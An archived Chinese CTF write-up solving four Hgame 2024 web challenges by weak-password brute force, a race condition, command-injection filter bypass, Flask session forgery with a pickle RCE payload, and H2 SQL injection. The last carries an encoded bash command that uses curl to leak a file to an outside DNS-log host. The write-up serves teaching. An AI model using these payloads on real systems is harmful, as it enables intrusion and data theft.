---
title: Hgame 2024 week 2
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2024/02/06/Hgame-2024-week-2
published_at: '2024-02-06'
archived_at: '2026-12-28'
category: 10-ctf-writeups
tags:
- WPs
summary: by:Infernity Select More Courses提示已经给的很明显了，弱密码爆破，拿上密码字典去burp里爆破。 爆出密码为qwert123 然后进入选课界面，发现已达到学分上限，没法选课，那就退出来看第一个增加学分的页面，给了提示：
  Race against time! 跟上次一样，无限发包，大概发个...
license: 版权归原作者所有
content_hash: sha256:37352c794cfdea1922bd321a1923b91f88ceb121bcd6686f5b517cb4aabbfd2a
---

> **原文标题**：Hgame 2024 week 2
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2024/02/06/Hgame-2024-week-2>
> **发布日期**：2024-02-06 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

by:Infernity

# **Select More Courses**

提示已经给的很明显了，弱密码爆破，拿上密码字典去burp里爆破。

![图片.png](./images/01.webp)

爆出密码为qwert123

然后进入选课界面，发现已达到学分上限，没法选课，那就退出来看第一个增加学分的页面，给了提示：

Race against time!

![图片.png](./images/02.webp)

跟上次一样，无限发包，大概发个几百个即可。

现在退回到选课界面，发现最高学分已经超出很多了。

![图片.png](./images/03.webp)

直接选课拿flag

**hgame{5ak_p45sW0rD_&_r4Ce_c0nDiT10n}**

# **What the cow say?**

回显输入的东西，怀疑后台是echo，试试内敛执行。

`ls`能看到回显，那这道题就是绕过过滤了。直接看看app.py，发现cat被过滤，试试`tac app.py`

![图片.png](./images/04.webp)

这是源码，发现过滤了这些。

根目录有个flag_is_here，那么因为过滤了flag，就用通配符。

`tac /f*`发现打不开，说这个是文件夹，那么进入这个文件夹看看。

`ls /f*`发现还有个flag文件，打开这个，同样用通配符：

`tac /f*/f*`

**hgame{C0wsay_be_c4re_aB0ut_ComMand_Injecti0n}**

# **myflask**

给了源码，在/flag接口处验证我们的session token 是不是admin，还给了SECRET_KEY

但是key需要我们先去破译

```python
currentDateAndTime = datetime.now(timezone('Asia/Shanghai'))
currentTime = currentDateAndTime.strftime("%H%M%S")
```

这段代码是获取当前时间。说明密钥是创建这个实例当时的时间，可以在创建实例之前自己在python里运行一下代码，得到当前时间，再把时间往后倒退几位来测试密钥。

接着就把username改成admin

![图片.png](./images/05.webp)

然后打入cookie，

```python
# For POST requests from admin
if session['username'] == 'admin':
    pickle_data=base64.b64decode(request.form.get('pickle_data'))
    # Tips: Here try to trigger RCE
    userdata=pickle.loads(pickle_data)
```

这一段是post传参pickle_data，然后pickle反序列化，别忘了payload还要base64加密一下。

```python
import pickle
import base64
class A(object):
    def __reduce__(self):
        return (eval,("__import__('os').popen('cat /flag').read()",))
a = A()
print(base64.b64encode(pickle.dumps(a)))
```

运行后打入payload。

**hgame{876a9e31bd250d49befe59230ca95882fd6d2a5d}**

# search4member

这道题给了docker包，里面是java编写的。

这道题看似是sql注入，其实是sql注入，只不过是java sql注入。

更近一步说是h2sql注入。

<https://www.anquanke.com/post/id/181032#h2-2>

```java
1'CREATE ALIAS EXEC AS CONCAT('void e(String cmd) throws java.io.IOException',
HEXTORAW('007b'),'java.lang.Runtime rt= java.lang.Runtime.getRuntime();
rt.exec(cmd);',HEXTORAW('007d'));
CALL EXEC('whoami');--+
```

但是这里不能直接执行命令，这里是无回显的。那么可以尝试curl外带文件，但是这道题不出网，那就只能DNS外带文件。

x=base64(curl `cat /f*`.你的DNS网址)

bash -c {echo,这里放x}|{base64,-d}|{bash,-i}

去在线网站找个DNSlog网址，拿到DNS网址后base64加密嵌入payload当中。

```java
1';CREATE ALIAS EXEC AS CONCAT('void e(String cmd) throws java.io.IOException',
HEXTORAW('007b'),'java.lang.Runtime rt= java.lang.Runtime.getRuntime();
rt.exec(cmd);',HEXTORAW('007d'));
CALL EXEC('bash -c {echo,Y3VybCBgY2F0IC9mKmAuaGNlczZoZmMucmVxdWVzdHJlcG8uY29t}|{base64,-d}|{bash,-i}
');--+
```

把这一段payload直接打进去，然后在dnslog查看request。

![图片.png](./images/06.webp)

**hgame{a124e279c953d7c44d4c839f209b004ff4261084}**
